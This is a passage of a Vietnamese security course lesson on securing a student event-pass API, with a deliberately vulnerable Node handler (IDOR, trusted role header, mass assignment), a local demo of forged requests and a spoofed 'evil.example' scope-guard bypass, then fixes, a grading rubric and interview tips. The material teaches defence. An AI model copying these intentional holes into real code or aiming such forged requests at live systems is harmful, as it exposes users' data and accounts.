  const userId = request.headers.get('x-user-id') ?? 'anonymous';
  const role = request.headers.get('x-user-role') ?? 'student';

  const passMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)$/);
  if (request.method === 'GET' &amp;&amp; passMatch) {
    const pass = passes.get(passMatch[1]);
    if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
    <span class="tok-comment">// LỖI [I]: quên kiểm chủ sở hữu (IDOR) — ai cũng đọc được mã QR người khác</span>
    return Response.json({ pass }, { status: 200 });
  }

  const checkinMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)&#92;/checkin$/);
  if (request.method === 'POST' &amp;&amp; checkinMatch) {
    const pass = passes.get(checkinMatch[1]);
    if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
    const body = await request.json();
    <span class="tok-comment">// LỖI [T][E][R][D]: không kiểm vai trò, nhận mọi trường body, không audit log, không rate limit</span>
    const updated = { ...pass, ...body, status: 'CHECKED_IN', checkedInBy: &#96;&#36;{userId}(&#36;{role})&#96; };
    passes.set(pass.id, updated);
    return Response.json({ pass: updated }, { status: 200 });
  }

  return Response.json({ error: 'ROUTE_NOT_FOUND' }, { status: 404 });
}

<span class="tok-comment">// --- Chạy minh hoạ khai thác cục bộ (chỉ trong tiến trình, URL 127.0.0.1) ---</span>
console.log('=== [1] UNSAFE LAB CONFIG &amp; BROKEN SCOPE GUARD (Lesson 0.1) ===');
console.log('Docker ports exposed:', unsafeDockerSpec.ports, '| privileged:', unsafeDockerSpec.privileged);
console.log('Scope guard accepts http://127.0.0.1.evil.example/api?:', isAllowedTargetUnsafe('http://127.0.0.1.evil.example/api'));
console.log('Scope guard accepts http://127.0.0.1:22/ (SSH port)?:', isAllowedTargetUnsafe('http://127.0.0.1:22/'));

console.log('&#92;n=== [2] STUDENT BLUNDERS: SECRET LEAK &amp; OAUTH HIJACK (Lesson 0.9) ===');
const leakedConfig = buildPublicConfigUnsafe(serverEnv);
console.log('Keys shipped to browser:', Object.keys(leakedConfig).join(', '));
console.log('Leaked payment secret:', leakedConfig.PAYMENT_API_SECRET);
console.log('Naive === webhook check:', verifyInternalWebhookUnsafe('sync_tok_fptu_77412b', serverEnv.INTERNAL_SYNC_TOKEN));

const preCreatedAccount = {
  email: 'linh@fpt.edu.vn',
  emailVerified: false,
  passwordHash: 'scrypt$attacker_set_this_password',
};
const hijacked = mergeOAuthAccountUnsafe(preCreatedAccount, {
  provider: 'google',
  sub: 'g-9001',
  email: 'linh@fpt.edu.vn',
  emailVerified: true,
});
console.log('After OAuth merge -&gt; emailVerified:', hijacked.emailVerified, '| attacker password still active?:', Boolean(hijacked.passwordHash));

console.log('&#92;n=== [3] RUBBER-STAMP THREAT MODEL (Lesson 0.2) ===');
console.log('STRIDE findings reported by unsafe checker:', evaluateThreatModelUnsafe(clubPassThreatModel).length);

console.log('&#92;n=== [4] UNHARDENED CLUBPASS API: IDOR + SPOOFED ADMIN + MASS ASSIGNMENT (Lessons 0.8 &amp; 0.2) ===');
const idorRes = await handleClubPassUnsafe(
  new Request('http://127.0.0.1:18503/api/passes/P-102', {
    headers: { 'x-user-id': 'sv-an', 'x-user-role': 'student' },
  })
);
const idorData = await idorRes.json();
console.log('sv-an reading sv-binh pass P-102 -&gt; HTTP', idorRes.status, '| leaked QR:', idorData.pass.secretQr);

const spoofRes = await handleClubPassUnsafe(
  new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-user-id': 'sv-an', 'x-user-role': 'staff' },
    body: JSON.stringify({ gate: 'A1', role: 'superadmin', vipBonus: 9999 }),
  })
);
const spoofData = await spoofRes.json();
console.log('sv-an forging staff checkin + extra fields -&gt; HTTP', spoofRes.status, '| vipBonus:', spoofData.pass.vipBonus, '| role:', spoofData.pass.role);</code></pre>

<div class="out">=== [1] UNSAFE LAB CONFIG &amp; BROKEN SCOPE GUARD (Lesson 0.1) ===
Docker ports exposed: [ '3000:3000' ] | privileged: true
Scope guard accepts http://127.0.0.1.evil.example/api?: true
Scope guard accepts http://127.0.0.1:22/ (SSH port)?: true

=== [2] STUDENT BLUNDERS: SECRET LEAK &amp; OAUTH HIJACK (Lesson 0.9) ===
Keys shipped to browser: APP_NAME, CAMPUS_CODE, SUPPORT_EMAIL, PAYMENT_API_SECRET, INTERNAL_SYNC_TOKEN, DATABASE_URL
Leaked payment secret: sk_live_clubpass_99281a
Naive === webhook check: true
After OAuth merge -&gt; emailVerified: true | attacker password still active?: true

=== [3] RUBBER-STAMP THREAT MODEL (Lesson 0.2) ===
STRIDE findings reported by unsafe checker: 0

=== [4] UNHARDENED CLUBPASS API: IDOR + SPOOFED ADMIN + MASS ASSIGNMENT (Lessons 0.8 &amp; 0.2) ===
sv-an reading sv-binh pass P-102 -&gt; HTTP 200 | leaked QR: QR-BINH-4409
sv-an forging staff checkin + extra fields -&gt; HTTP 200 | vipBonus: 9999 | role: superadmin</div>

<p>Dừng lại một nhịp nhìn bảng output trên để thấy vì sao phải khoá chặt Mục 0 trước khi bước sang SQL injection hay XSS ở các chương sau: một container lab mở hở sẽ phơi ra cả mạng Wi-Fi trường; một câu <code>startsWith</code> lỏng lẻo dễ khiến script test lạc sang tên miền lạ; lệnh rải <code>{ ...env }</code> đem luôn khoá thanh toán gửi xuống trình duyệt; gộp OAuth không xoá mật khẩu cũ để kẻ xấu giữ cửa sau; và tin header client cho phép sinh viên lấy trộm mã QR lẫn tự phong quyền ban tổ chức.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Vá rò rỉ bí mật hoặc mount bằng danh sách đen (<code>delete cfg.PAYMENT_API_SECRET</code> hay chỉ chặn vài thư mục).</strong> Nếu bạn chép cả <code>process.env</code> rồi xoá từng biến bí mật bằng <code>delete</code>, đó là <strong>danh sách đen (denylist)</strong>: tuần sau đồng đội thêm biến <code>STRIPE_WEBHOOK_SECRET</code> hay <code>DATABASE_URL</code> mà quên cập nhật danh sách xoá là lộ ngay. Bẫy danh sách đen này cũng xảy ra y hệt khi kiểm Docker mount — chỉ chặn <code>/etc</code>, <code>/root</code>, <code>/home</code>, <code>/Users</code> và <code>docker.sock</code> vẫn để lọt <code>/proc</code>, <code>/sys</code>, <code>/var</code>, <code>/opt</code> hay đường dẫn tương đối <code>../</code>. Luôn xây cấu hình công khai, dữ liệu nhận vào và thư mục mount từ <strong>danh sách trắng (allowlist)</strong> rõ ràng.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Kiểm URL bằng so tiền tố chuỗi lỏng lẻo (<code>url.startsWith('http://127.0.0.1')</code>) thay vì phân tích cấu trúc URL.</strong> Gọi <code>startsWith()</code> <em>không phải</em> là danh sách đen — nó hỏng vì bạn đang so một chuỗi thô thay vì phân tích cấu trúc URL (giao thức, tên miền, cổng). Hậu quả là <code>http://127.0.0.1.evil.example/api</code> lẫn <code>http://127.0.0.1:22/</code> đều lọt qua dễ dàng. Luôn phân tích bằng <code>new URL()</code> rồi kiểm riêng <code>parsed.protocol</code>, <code>parsed.hostname</code> và số cổng đã giải quyết.</p></div>

<h3>Gợi ý theo 3 bậc — mở dần từng bậc khi thật sự kẹt</h3>
<p>Hãy tự viết <code>chay/sec-0-3-lab/my-fix.mjs</code> trước. Chỉ đọc Bậc 1 khi cần hướng nghĩ, Bậc 2 để xem đúng hàm chuẩn của Node.js và Bậc 3 để khớp chính xác hợp đồng đầu vào/đầu ra với bộ chấm 10 điểm.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bậc 1 · Hướng nghĩ</span><span class="lz-t">Khoá từng ranh giới bằng cấu trúc</span><span class="lz-d">Tự hỏi 4 câu: (1) Làm sao tách chuỗi cổng Docker <code>host:hostPort:containerPort</code>, chỉ cho phép mount trong thư mục dự án hoặc named volume, và phân tích URL bằng <code>new URL()</code> để kiểm riêng <code>hostname</code> và <code>port</code>? (2) Làm sao chỉ nhặt đúng các trường công khai, so secret theo thời gian hằng, và xác minh email từ IdP trước khi quyết định có xoá <code>passwordHash</code> khi gộp OAuth? (3) Cờ nào của mỗi route kích hoạt từng chữ trong 6 chữ STRIDE? (4) Làm sao thay <code>x-user-id</code>/<code>x-user-role</code> bằng token ký mật mã rồi mới đếm rate limit theo đúng người dùng đã xác thực?</span></div>
  <div class="lz-step"><span class="lz-k">Bậc 2 · Hàm chuẩn &amp; bẫy biên</span><span class="lz-t">Các API Node.js và chi tiết dễ vấp</span><span class="lz-d">Với Docker mount, giải đường dẫn nguồn theo <code>path.resolve(spec?.projectDir ?? process.cwd())</code> rồi kiểm <code>resolvedHost === root || resolvedHost.startsWith(root + path.sep)</code> (cộng thêm <code>path.sep</code> chặn thư mục anh em kiểu <code>/workspace/clubpass-lab-evil</code> lọt qua), đồng thời cho phép named volume khớp <code>/^[a-zA-Z0-9][a-zA-Z0-9_.-]*$/</code>. Với phạm vi URL, kiểm <code>parsed.protocol</code> (<code>http:</code>/<code>https:</code>), <code>LOOPBACK_HOSTS.has(parsed.hostname)</code> (IPv6 vòng lặp giữ ngoặc vuông: <code>'[::1]'</code>) và cổng mặc định (<code>80</code>/<code>443</code>). Với <code>crypto.timingSafeEqual(a, b)</code>, đổi cả hai chuỗi qua <code>Buffer.from(s, 'utf8')</code> và trả <code>false</code> ngay nếu <code>a.length !== b.length</code> (tránh <code>RangeError</code>). Với gộp OAuth, kiểm <code>oauthProfile?.emailVerified === true</code> và so khớp email sau <code>trim().toLowerCase()</code> trước. Với <code>createClubPassAppSafe</code>, xác thực Bearer token HMAC trước khi đếm rate limit theo <code>actor.userId</code> (và nhớ ở môi trường thật cần thêm tầng giới hạn theo IP từ reverse proxy tin cậy cho request chưa xác thực).</span></div>
  <div class="lz-step"><span class="lz-k">Bậc 3 · Gần lời giải</span><span class="lz-t">Chữ ký hàm &amp; mã lỗi khớp bộ chấm</span><span class="lz-d"><code>auditDockerLabSpecSafe</code> trả <code>{ safe, findings }</code> dùng đúng 6 mã luật ở Yêu cầu 2 (hỗ trợ tuỳ chọn <code>spec.projectDir</code> cho danh sách trắng mount). <code>assertSafeLabTargetSafe</code> ném <code>INVALID_URL</code>, <code>DISALLOWED_PROTOCOL</code>, <code>OUT_OF_SCOPE_HOST</code> hoặc <code>DISALLOWED_LAB_PORT</code>. <code>buildPublicConfigSafe</code> trả đúng <code>{ appName, campusCode, supportEmail }</code>. <code>mergeOAuthAccountSafe</code> ném <code>OAUTH_EMAIL_NOT_VERIFIED</code> hoặc <code>OAUTH_EMAIL_MISMATCH</code> nếu hồ sơ IdP chưa xác minh hoặc lệch email. <code>evaluateThreatModelSafe</code> trả mảng lỗi có <code>{ route, strideCode, threat, missingControl }</code> (8 lỗi trước khi vá, 0 sau khi vá). <code>createClubPassAppSafe</code> trả <code>{ handleRequest, getAuditLogs }</code> với HTTP <code>401</code> (thiếu/sai token), <code>403</code> (IDOR hoặc không phải <code>staff</code>), <code>400</code> (dư trường hoặc <code>gate</code> không khớp <code>/^[A-Z][0-9]{1,2}$/</code>) và <code>429</code> (vượt rate limit).</span></div>
</div>

<h3>Bảng tiêu chí chấm điểm (Rubric — tổng 10 điểm)</h3>
<p>Bài làm của bạn được chấm tự động bởi đúng 10 ca kiểm thử trong <code>03-bo-test-cham-diem.mjs</code>. Mục tiêu tối thiểu <strong>8,0/10</strong> để đạt và <strong>10,0/10</strong> trước khi chốt Mốc dự án 0:</p>

<table>
  <thead>
    <tr><th>Mảng kiến thức (Bài Chương 0)</th><th>Tiêu chí kiểm tra</th><th>Test trong bộ chấm</th><th>Điểm</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>1. Phòng lab an toàn &amp; chốt phạm vi (Bài 0.1)</strong></td><td>Bắt đủ 6 lỗi cách ly Docker (cổng không gắn <code>127.0.0.1</code>, mount vượt ngoài danh sách trắng <code>projectDir</code> như <code>docker.sock</code>, <code>/proc</code>, <code>../</code> hay thư mục trùng tiền tố, <code>privileged</code>, thiếu <code>capDrop: ['ALL']</code>, thiếu <code>noNewPrivileges</code>, thiếu giới hạn RAM/PID) và cho qua cấu hình chuẩn có bind-mount trong dự án / named volume; phân tích URL bằng <code>new URL()</code> chặn tên miền giả, <code>file:</code>, cổng <code>22</code> và cho phép <code>127.0.0.1</code>, <code>localhost</code>, <code>[::1]</code> ở cổng lab</td><td>Test #1, #2</td><td><strong>2,5</strong></td></tr>
    <tr><td><strong>2. Sai lầm nền tảng sinh viên (Bắt đầu 2/2)</strong></td><td>Cấu hình công khai dùng danh sách trắng lọc sạch mọi biến bí mật (kể cả biến mới thêm sau); kiểm webhook thời gian hằng từ chối sai giá trị, sai độ dài không sập lỗi và giá trị không phải chuỗi; gộp OAuth bắt buộc email từ IdP đã xác minh và khớp chuẩn hoá (<code>OAUTH_EMAIL_NOT_VERIFIED</code> / <code>OAUTH_EMAIL_MISMATCH</code>), xoá <code>passwordHash</code> trên tài khoản chưa xác thực nhưng giữ nguyên trên tài khoản đã xác thực</td><td>Test #3, #4, #5</td><td><strong>2,5</strong></td></tr>
    <tr><td><strong>3. Kiểm tự động STRIDE (Bài 0.2)</strong></td><td>Bắt đủ cả 6 nhóm STRIDE (tổng 8 phát hiện) trên các tuyến ClubPass chưa tăng cứng và giảm sạch về <code>0</code> khi đủ chốt chặn nền</td><td>Test #6, #7</td><td><strong>2,0</strong></td></tr>
    <tr><td><strong>4. Tăng cứng ClubPass lúc chạy (Bắt đầu 1/2 &amp; Bài 0.2)</strong></td><td>Chặn giả mạo header/token (<code>401</code>) và đọc trộm IDOR (<code>403</code>) trong khi chủ vé đọc bình thường; chặn sinh viên check-in (<code>403</code>) và dư trường JSON (<code>400</code>) kèm ghi nhật ký kiểm toán khi <code>staff</code> check-in hợp lệ; giới hạn tần suất theo <code>actor.userId</code> trả <code>429</code> kể cả khi đổi <code>x-client-ip</code></td><td>Test #8, #9, #10</td><td><strong>3,0</strong></td></tr>
    <tr><td colspan="3"><strong>Tổng điểm</strong></td><td><strong>10,0</strong></td></tr>
  </tbody>
</table>

<h3>Bên Spring Boot / Java: nền tảng Giai đoạn 0 tương đương</h3>
<p>Nếu lúc thực tập OJT ở FPT Software hoặc làm đồ án Java bạn dùng Spring Boot (<a href="/courses/spring-boot">khoá Spring Boot</a>) thay vì Node.js/Express, nguyên lý bảo mật Giai đoạn 0 vẫn giữ nguyên — chỉ khác cú pháp. Giải thích nhanh 3 chú thích (annotation) Java dùng ngay bên dưới: <code>@Profile("lab")</code> chỉ bật lớp cấu hình đó khi bạn chạy kèm hồ sơ <code>lab</code> ở máy cục bộ (không bao giờ bật lên máy chủ thật); <code>@Value("&#36;{...}")</code> nạp bí mật từ biến môi trường phía máy chủ thay vì viết cứng vào mã; còn <code>@PreAuthorize("hasRole('STAFF')")</code> yêu cầu Spring Security (khi đã bật <code>@EnableMethodSecurity</code>) kiểm tra vai trò người dùng đã xác thực ngay phía máy chủ trước khi cho hàm chạy. Để chống <strong>Mass Assignment (Gán hàng loạt)</strong>, bạn chỉ nhận DTO hẹp <code>CheckinRequest</code> ở <code>@RequestBody</code> — <strong>không bao giờ bind thẳng JSON vào entity JPA</strong> (<code>PassEntity</code>) — và lưu ý Spring Boot <strong>mặc định TẮT</strong> cờ báo lỗi khi gặp trường thừa, nên bạn bắt buộc phải khai báo rõ <code>spring.jackson.deserialization.fail-on-unknown-properties=true</code> trong <code>application.properties</code>. <em>(Đoạn mã Java này chỉ minh hoạ cú pháp, không chạy trong thư mục demo Node của bài; nó có cùng hành vi với các chốt chặn đã kiểm chứng trong <code>02-loi-giai-clubpass.mjs</code>.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Minh hoạ Spring Boot tương đương các chốt chặn Chương 0 (không chạy trong bài lab Node này)</span>
<span class="tok-comment">// application-lab.properties: server.address=127.0.0.1  (chỉ lắng nghe máy cục bộ, không mở 0.0.0.0)</span>
<span class="tok-comment">// application.properties: spring.jackson.deserialization.fail-on-unknown-properties=true  (Spring Boot MẶC ĐỊNH TẮT cờ này!)</span>

@Profile("lab")
@Configuration
public class LocalLabGuardConfig {
    <span class="tok-comment">// Chỉ kích hoạt khi chạy cục bộ với --spring.profiles.active=lab</span>
}

@RestController
@RequestMapping("/api")
public class ClubPassController {

    <span class="tok-comment">// Bí mật ở lại phía máy chủ qua @Value; DTO công khai chỉ lộ đúng các trường cho phép</span>
    @Value("&#36;{clubpass.internal.sync-token}")
    private String expectedSyncToken;

    public record PublicConfigDto(String appName, String campusCode, String supportEmail) {}
    public record CheckinRequest(@NotBlank @Pattern(regexp = "^[A-Z][0-9]{1,2}$") String gate) {}

    public boolean verifyWebhookConstantTime(String received) {
        if (received == null || expectedSyncToken == null) return false;
        <span class="tok-comment">// MessageDigest.isEqual so sánh mảng byte theo thời gian hằng trong Java</span>
        return MessageDigest.isEqual(
            received.getBytes(StandardCharsets.UTF_8),
            expectedSyncToken.getBytes(StandardCharsets.UTF_8)
        );
    }

    @GetMapping("/passes/{id}")
    public PassDto getPass(@PathVariable String id, @AuthenticationPrincipal UserPrincipal actor) {
        PassEntity pass = passRepository.findById(id).orElseThrow();
        <span class="tok-comment">// [I] Kiểm quyền chủ sở hữu phía máy chủ — chặn IDOR ngay cả khi có HTTPS và đã đăng nhập</span>
        if (!pass.getOwnerId().equals(actor.getUserId()) &amp;&amp; !actor.hasRole("STAFF")) {
            throw new AccessDeniedException("FORBIDDEN_NOT_OWNER");
        }
        return PassDto.from(pass);
    }

    @PreAuthorize("hasRole('STAFF')") <span class="tok-comment">// Cần @EnableMethodSecurity trên SecurityConfig</span>
    @PostMapping("/passes/{id}/checkin")
    public PassDto checkin(@PathVariable String id, @Valid @RequestBody CheckinRequest body,
                           @AuthenticationPrincipal UserPrincipal actor) {
        <span class="tok-comment">// [T][E][R] Mass Assignment ⇒ chỉ nhận DTO CheckinRequest (không bind thẳng vào PassEntity),</span>
        <span class="tok-comment">// đặt rõ spring.jackson.deserialization.fail-on-unknown-properties=true + @Valid + ghi nhật ký kiểm toán</span>
        auditLogService.record(actor.getUserId(), "CHECKIN_PASS", id, body.gate());
        return passService.markCheckedIn(id, body.gate(), actor.getUserId());
    }
}</code></pre>

<h3>Góc thực tế: sự cố thật có nguồn, "nếu… thì sao" và ở công ty làm thế nào</h3>
<p>Từng hàm bạn vừa viết trong bài lab đều đối chiếu thẳng với những sự cố có thật đã gây thiệt hại lớn — và cả những lỗi thật bắt được trên một dự án sinh viên đang chạy thực tế:</p>
<ul>
  <li><strong>Docker daemon và container mở mặc định (chiến dịch Kinsing &amp; TeamTNT từ năm 2020, báo cáo bởi Aqua Security Team Nautilus &amp; Palo Alto Unit 42):</strong> các bot quét tự động rà liên tục các IP công khai tìm cổng Docker API không xác thực (<code>2375/tcp</code>) và các container gắn <code>0.0.0.0</code>, rồi nhanh chóng thả mã đào tiền ảo hoặc nhảy ra máy chủ thật. Cần tách bạch rõ hai lớp bảo vệ khác nhau: (1) <strong>không bao giờ mở <code>dockerd</code> qua TCP không xác thực</strong> — chỉ dùng socket Unix cục bộ hoặc SSH/TLS có xác thực (cờ gắn cổng của từng container không hề chạm tới cổng daemon); và (2) <strong>gắn cổng container lab vào <code>127.0.0.1</code></strong> kèm <code>--cap-drop=ALL</code> và <code>no-new-privileges</code> để app lab cố ý có lỗ không phơi ra mạng LAN/Wi-Fi và hạn chế leo thang nếu bị khai thác.</li>
  <li><strong>Lộ khoá bí mật trong mã nguồn hoặc gói gửi trình duyệt (Uber 2016 theo công bố FTC/DOJ; và sự cố thật của một dự án sinh viên ngày 02/07/2026):</strong> trong vụ Uber năm 2016 (công bố tháng 11/2017), kẻ tấn công vào kho GitHub riêng tư chưa bật MFA rồi lấy khoá AWS nhúng trong mã để tải dữ liệu trên Amazon S3. Gần gũi hơn, ở một dự án sinh viên thật chạy production, khoá API bên thứ ba từng bị gắn biến <code>NEXT_PUBLIC_*</code> nên biên dịch thẳng vào mã trình duyệt — vừa làm lộ khoá vừa khiến tính năng hỏng khi thiếu biến lúc build, buộc nhóm chuyển sang proxy qua backend.</li>
  <li><strong>Lỗi xác thực và ranh giới tin cậy tinh vi (Facebook "View As" tháng 9/2018 theo công bố Facebook Newsroom/Engineering; và đợt rà soát mã của một dự án sinh viên thật ngày 15/11/2026):</strong> sự cố Facebook năm 2018 xảy ra khi 3 tính năng bình thường ghép lại vượt qua ranh giới tin cậy, vô tình sinh ra access token của người bị xem. Cũng với kiểu lỗi logic như vậy, một đợt đọc rà soát mã trên dự án sinh viên thật (15/11/2026 — <em>phát hiện khi soát mã, chưa ghi nhận bị khai thác ngoài thực tế</em>) đã bắt trúng cả hai lỗi bạn vừa vá ở Phần 2: gộp đăng nhập OAuth vào tài khoản chưa xác thực bật <code>emailVerified: true</code> nhưng giữ nguyên mật khẩu đăng ký trước (lỗi chiếm tài khoản trước — pre-account hijacking), kèm một tuyến nội bộ so <code>X-Internal-Token</code> bằng <code>===</code> thay vì <code>crypto.timingSafeEqual</code>. Trước đó một ngày (14/11/2026 — <em>tái hiện an toàn trong MinIO lab, chưa thấy khai thác trên production</em>), chính thói quen dựng lab cục bộ cũng giúp bắt sớm hai luồng tải tệp ký sẵn tin nguyên <code>Content-Type</code> phía client và thiếu kiểm chủ sở hữu khoá object.</li>
  <li><strong>Chậm vá lỗ hổng và mù giám sát (Equifax 2017 — CVE-2017-5638, báo cáo U.S. GAO-18-559 &amp; NVD; Capital One 2019 theo công bố DOJ):</strong> cổng khiếu nại Apache Struts chưa vá của Equifax bị khai thác suốt nhiều tháng một phần vì chứng chỉ kiểm tra TLS giám sát đã hết hạn; còn tường lửa ứng dụng cấu hình sai ở Capital One mở đường cho SSRF chạm tới dịch vụ metadata AWS <code>169.254.169.254</code>. Cả hai vụ chứng minh Giai đoạn 0 bắt buộc phải lập danh sách tài sản, vẽ ranh giới tin cậy và thiết kế ghi log ngay từ đầu thay vì đợi sát ngày ra mắt.</li>
</ul>

<p><strong>Nếu… thì sao?</strong> Nếu bạn bỏ qua Giai đoạn 0 trong đồ án nhóm SWP391 vì nghĩ "chỉ là web demo nộp hội đồng thôi mà", ba chuyện rất hay xảy ra: (1) một thành viên đẩy nhầm <code>.env</code> lên Git hoặc mở cổng quản trị trên Wi-Fi trường rồi nhóm khác — hoặc bot quét VPS — mò vào được; (2) lúc bảo vệ, giám khảo hỏi "làm sao chặn sinh viên A đổi <code>/passes/101</code> thành <code>/passes/102</code>?" và cả nhóm mới giật mình vì chưa từng kiểm chủ sở hữu phía máy chủ; (3) không có nhật ký kiểm toán hay test hồi quy để chứng minh bản sửa không bị ghi đè mất sau lần merge gấp nửa đêm.</p>

<table>
  <thead>
    <tr><th>Cách làm tưởng đủ (CHƯA ĐỦ)</th><th>Vì sao vẫn hỏng ngoài thực tế</th><th>Cách làm ĐÚNG tận gốc</th></tr>
  </thead>
  <tbody>
    <tr><td>Ẩn nút "Check-in" trên giao diện React/Next.js với tài khoản sinh viên</td><td>Ai cũng mở được DevTools hoặc gọi <code>curl POST /api/passes/P-101/checkin</code>, đi thẳng qua API bỏ qua giao diện.</td><td>Luôn xác minh phiên ký mật mã và kiểm <code>actor.role === 'staff'</code> phía máy chủ trên mọi request.</td></tr>
    <tr><td>Chạy <code>docker run -p 3000:3000</code> rồi tin tưởng tường lửa laptop (vd UFW trên Linux)</td><td>Docker chèn luật <code>iptables</code> trước luật UFW mặc định và mở trên <code>0.0.0.0</code>, phơi app thử có lỗ ra cả mạng Wi-Fi trường.</td><td>Gắn rõ vòng lặp cục bộ: <code>-p 127.0.0.1:3000:3000</code> + <code>--cap-drop=ALL</code> + <code>--security-opt=no-new-privileges</code>.</td></tr>
    <tr><td>Viết file PDF mô hình mối đe doạ 5 trang lúc mở dự án rồi cất tủ luôn</td><td>Mã nguồn đổi mỗi sprint; tuyến API và tích hợp mới mọc thêm mà không có chốt chặn, còn file PDF thành đồ cũ.</td><td>Giữ tài liệu STRIDE ngắn gọn trong thư mục <code>docs/</code> của Git, cập nhật ở các PR rủi ro và chuyển các luật quan trọng thành test tự động.</td></tr>
    <tr><td>Giới hạn tần suất (rate limit) bằng header <code>x-client-ip</code> / <code>x-forwarded-for</code> nguyên bản — hoặc chỉ đặt rate limit sau bước xác thực</td><td>Kẻ tấn công đổi header IP ở mỗi request để có hạn mức vô tận; còn nếu chỉ giới hạn <em>sau</em> xác thực thì flood ẩn danh hoặc dò token chỉ nhận <code>401</code> mà không bị chặn.</td><td>Xếp hai tầng: (1) tầng giới hạn theo IP ở reverse proxy tin cậy cho request chưa xác thực, cộng thêm (2) tầng giới hạn theo <code>actor.userId</code> đã xác thực.</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Xem nhẹ sự khác nhau giữa <code>403 Forbidden</code> và <code>404 Not Found</code> khi chặn IDOR.</strong> Trong bài lab này, <code>GET /api/passes/:id</code> trả <code>403 FORBIDDEN_NOT_OWNER</code> để bạn nhìn thật rõ sự khác biệt giữa "vé có tồn tại nhưng không phải chủ" và "sai đường dẫn" khi học. Ở hệ thống thật có mã số tuần tự nhạy cảm (như hồ sơ bệnh án hay hoá đơn riêng tư), trả <code>403</code> vô tình báo cho kẻ xấu biết mã ID đó có tồn tại (<em>liệt kê đối tượng — object enumeration</em>), nên các đội kỹ thuật thường cố ý trả chung <code>404 Not Found</code> cho cả hai trường hợp — kết hợp dùng UUID khó đoán.</p></div>

<h4>Ở công ty làm thế nào</h4>
<p>Trước khi viết tính năng cho một dịch vụ mới hoặc một hạng mục lớn, các đội kỹ thuật chạy một quy trình khởi động bảo mật Giai đoạn 0 gọn nhẹ chỉ tốn chưa tới một tiếng:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1 · Vệ sinh kho mã</span><span class="lz-t">Khoá bí mật &amp; lab cục bộ</span><span class="lz-d">Cấu hình <code>.gitignore</code>, bật GitHub Push Protection / quét bí mật, và kèm <code>docker-compose.yml</code> chỉ lắng nghe <code>127.0.0.1</code> với dữ liệu giả lập — tuyệt đối không chép CSDL thật về máy.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2 · STRIDE 20 phút</span><span class="lz-t">Soi bản thiết kế (RFC / Design Doc)</span><span class="lz-d">Liệt kê tài sản quan trọng, vẽ ranh giới tin cậy và gắn thẳng tiêu chí nghiệm thu bảo mật ("tuyến check-in chỉ cho <code>staff</code>, ghi <code>actorId</code>, trả <code>403</code> với sinh viên") vào từng ticket sprint.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3 · Test bảo mật</span><span class="lz-t">Biến mối đe doạ thành test CI</span><span class="lz-d">Mỗi rủi ro lớn đều có một ca kiểm thử phủ định (token giả, thử IDOR, gửi thừa trường JSON, gửi dồn vượt ngưỡng) chạy tự động trên mọi Pull Request.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4 · Cập nhật sống</span><span class="lz-t">Soi lại khi đổi ranh giới</span><span class="lz-d">Hễ có PR thêm luồng đăng nhập, tải tệp, webhook hoặc gọi API ngoài, người duyệt PR chạy lại vòng kiểm STRIDE 5 phút trước khi bấm merge.</span></div>
</div>

<h4>Phỏng vấn viên sẽ hỏi</h4>
<ul>
  <li><strong>Câu 1: "Bạn mới vào một dự án backend sắp ra mắt. Ngày đầu tiên bạn rà soát bảo mật những gì trước?"</strong><br><em>Gợi ý trả lời ngắn:</em> Dành 20 phút lập danh sách tài sản và ranh giới tin cậy (STRIDE), kiểm tra xem có bí mật nào lọt trong Git hoặc gói frontend không, xác minh mọi bước xác thực/phân quyền/chủ sở hữu đều nằm ở máy chủ thay vì tin header hay ẩn nút UI, đảm bảo môi trường thử không mở công khai, rồi viết test hồi quy phủ định cho các endpoint rủi ro nhất.</li>
  <li><strong>Câu 2: "Vì sao phải dùng <code>crypto.timingSafeEqual</code> thay cho <code>===</code> khi so webhook token nội bộ, và quên kiểm độ dài thì dính lỗi gì?"</strong><br><em>Gợi ý trả lời ngắn:</em> Toán tử <code>===</code> dừng ngay ở byte lệch đầu tiên nên tiền tố khớp nhiều byte hơn sẽ tốn thời gian lâu hơn đôi chút; <code>timingSafeEqual</code> so toàn bộ các byte với thời gian hằng để chống tấn công đo thời gian (dù với chuỗi ngắn qua mạng nhiễu thì khó khai thác thực tế, dùng <code>timingSafeEqual</code> chỉ tốn một dòng và là thói quen kỹ thuật bắt buộc). Trong Node.js, nếu hai <code>Buffer</code> khác độ dài byte thì <code>timingSafeEqual</code> sẽ ném <code>RangeError</code>, nên luôn phải kiểm kiểu chuỗi và <code>a.length !== b.length</code> trước.</li>
  <li><strong>Câu 3: "Khi người dùng đăng nhập Google OAuth bằng email đã có tài khoản mật khẩu nhưng CHƯA xác thực email, có nên chỉ bật <code>emailVerified = true</code> không?"</strong><br><em>Gợi ý trả lời ngắn:</em> Không — bắt buộc phải qua hai bước kiểm tra. Thứ nhất, chỉ gộp khi nhà cung cấp OAuth xác nhận đã kiểm chứng email (như claim <code>email_verified === true</code> của Google) và email sau khi chuẩn hoá khớp tài khoản cũ — nếu gộp từ IdP không xác minh email thì chính điều đó đã là lỗ chiếm tài khoản. Thứ hai, kể cả khi IdP đã xác minh, họ chỉ chứng minh người đang đăng nhập hiện tại sở hữu email, không chứng minh người đó tạo mật khẩu cũ, nên phải xoá <code>passwordHash</code> về <code>null</code> (và thu hồi phiên cũ nếu có) để khoá cửa kẻ đã đăng ký trước.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
